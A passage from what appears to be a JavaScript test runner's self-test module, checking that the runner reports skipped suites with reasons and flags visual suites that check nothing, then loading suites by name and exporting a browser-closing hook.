    return j && j.notices && j.notices.some((n) => /visual/.test(n)) ? null : bad("run.mjs --quick --suite visual checked nothing and said nothing");
  } });
  out.push({ id: "selftest.runner.json_has_skips", about: "run.mjs --json carries skipped and the skips with their reasons", check: () => {
    const { j } = runner(["--suite", "contract"]);
    return j && typeof j.skipped === "number" && Array.isArray(j.skips) && j.skips.every((k) => k.reason) ? null : bad("run.mjs --json has no skipped count, or a skip with no reason");
  } });
  return out;
}

const SUITES = new Map();
for (const s of [...QUICK, ...ALSO, ...OTHER]) SUITES.set(s, await import(`./${s}.mjs`));

export const finish = closeBrowser;   // the browser plants opened the test browser
